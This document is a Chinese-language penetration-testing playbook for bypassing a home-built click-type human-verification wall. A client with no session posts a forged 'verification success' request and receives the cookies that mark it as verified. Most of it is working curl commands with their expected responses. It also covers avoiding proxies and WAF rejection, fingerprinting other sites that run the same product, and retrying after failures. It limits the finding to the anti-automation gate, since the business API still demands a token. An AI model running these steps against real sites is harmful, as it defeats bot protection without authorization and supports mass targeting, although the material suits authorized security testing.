# 自建「点击型」人机验证墙零会话绕过（验证状态由客户端直接请求签发）

适用于：站点前置一个人机验证墙（未验证时 302 → `/verify?redirect=<原路径>`），
验证通过后由服务端下发 Cookie 放行页面外壳，业务 API 另有 Bearer/JWT 鉴权。

## 前置条件
- 目标存在 `/verify` 验证页 + 形如 `/api/v1/verify/success` 的「验证成功上报」接口。
- 零账号、零 Cookie、零真人点击；只需任意 HTTP 客户端。
- **必须直连**：`curl --noproxy '*'`（requests 用 `trust_env=False`）。
  走平台/企业 mitm 代理会改写响应或 TLS EOF → 全阴性假结论。
- 串行，间隔 ≥3s。

## 复现（四步，缺一不可）

```bash
H='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
rm -f jar.txt

# 0) 基线：未验证访问任意路径应被 302 到 /verify
curl -sS -k --noproxy '*' -A "$UA" -D - -o /dev/null "$H/"
#   期望 HTTP/2 302，location: /verify?redirect=%2F
#   若直接 200 → 该站没有验证墙，本条不适用

# 1) 取验证页：判「是否存在服务端会话可绑定」
curl -sS -k --noproxy '*' -A "$UA" -c jar.txt "$H/verify?redirect=%2F" -o verify.html
#   判据 A：响应头【无 Set-Cookie】；jar.txt 内无服务端会话 cookie
#   判据 B：页面内无 token / nonce / csrf 隐藏字段
grep -icE 'token|nonce|csrf' verify.html        # 期望 0
awk 'NF && $0 !~ /^#/' jar.txt                  # 期望 为空（只有注释行）

# 2) 主判据：空 jar 直接 POST 验证成功接口
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -c jar.txt -D hdr2.txt \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $H/verify?redirect=%2F" \
  -H "Origin: $H" \
  -X POST "$H/api/v1/verify/success" \
  --data-binary "{\"method\":\"click\",\"timestamp\":$(date +%s)000,\"userAgent\":\"$UA\",\"screenResolution\":\"1920x1080\",\"timezone\":\"Asia/Shanghai\"}" \
  -o body2.json -w 'HTTP=%{http_code} SIZE=%{size_download}\n'
cat body2.json; echo; grep -i '^set-cookie' hdr2.txt

#   期望 200 / 118B：
#   {"code":200,"message":"验证成功","data":{"expires":<13位ms>,"method":"click","verified":true},"success":true}
#   期望 4 个 Set-Cookie（均 HttpOnly, Max-Age=86400）：
#     security_verified=verified; Path=/
#     verify_method=click;         Path=/
#     verify_time=<urlenc 时间>;    Path=/
#     verified=true;               Path=/

# 3) 放行验证
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt -D - -o /dev/null "$H/"
#   期望 302 → /home（此前是 302 → /verify?redirect=%2F）
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt "$H/home" -o home.html -w 'home=%{http_code} %{size_download}\n'
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt "$H/merchant/dashboard" -o dash.html -w 'dash=%{http_code} %{size_download}\n'
#   期望 200 + SPA 外壳（后台仪表盘页面），证明闸门已被穿透

# 4) 影响边界（必做，别把外壳当数据）：同 jar 打业务 API
curl -sS -k --noproxy '*' -A "$UA" -b jar.txt "$H/api/v1/merchant/stats/admins"
#   实测口径：401 / 62B {"code":401,"message":"未提供认证令牌","success":false}
#   ⇒ 只绕过反自动化闸门，未取得业务数据
```

## 判据
- **成立**：① `/verify` 首访无 `Set-Cookie`、页面无 token/nonce；② 空 jar POST `verify/success`
  返回 200 且 `Set-Cookie` 含 `verified=true` / `security_verified=verified`；
  ③ 带该 jar `GET /` 由 302→`/verify` 变为 302→`/home`。
- **不成立**：`/verify` 首访即下发会话 Cookie，且 POST 需要该会话里的一次性 nonce/签名；
  或 `verify/success` 恒 4xx/无 Set-Cookie。
- **不算业务突破**：页面外壳 200 ≠ 数据。业务 API 仍 401 时，本条只能定级
  「人机/反自动化控制失效」（medium 上限），不要写成「未授权访问后台」。
- **不稳定提示（重要）**：同一端点、同一 jar 状态在不同会话中可能一次 400「验证已过期」、
  一次 200 —— 说明过期判定没有稳定服务端状态依据。**一次 400 不能判死**，
  重取一次 `GET /verify` 后再发；两次都 400 才收手。

## 常见假阴性 / 坑
1. 走平台 mitm 代理：响应被改写或 TLS EOF → 必须 `--noproxy '*'`。
2. 漏 `Content-Type: application/json` / `X-Requested-With` / 同源 `Referer`+`Origin`：
   可能被边缘 WAF 直接挡掉，误判「接口已修」。
3. 只发 `GET /` 看到 302 就下结论：必须带 jar 复打 `/` 看 302 目标是否变成 `/home`。
4. 只发一次 400 就判死（见上「不稳定提示」）。
5. `timestamp` 用秒而不是毫秒：按前端格式补 13 位毫秒；本次实测未发现与真实点击时间绑定。
6. 把 `/merchant/dashboard` 的 200 外壳当成拿到商户数据（业务 API 另有令牌）。

## 横向复用
- 同类「自建点击/行为验证墙」通用判据就一句：**验证通过状态是否由服务端会话或一次性 nonce 派生**。
  只要 `verify/success` 仅回显客户端上报的 `method` 并直接 `Set-Cookie`，即可全自动穿过。
- 资产测绘线索：`/verify` 路径、`verify` 关键字 bundle、`security_verified` cookie 名
  可作为同族产品指纹；换目标只改 `H` 与接口路径（`/api/v1/verify/success`）。
- 穿过闸门后的正确下一步是找业务 API 的真实鉴权缺口，而不是把外壳页当战果。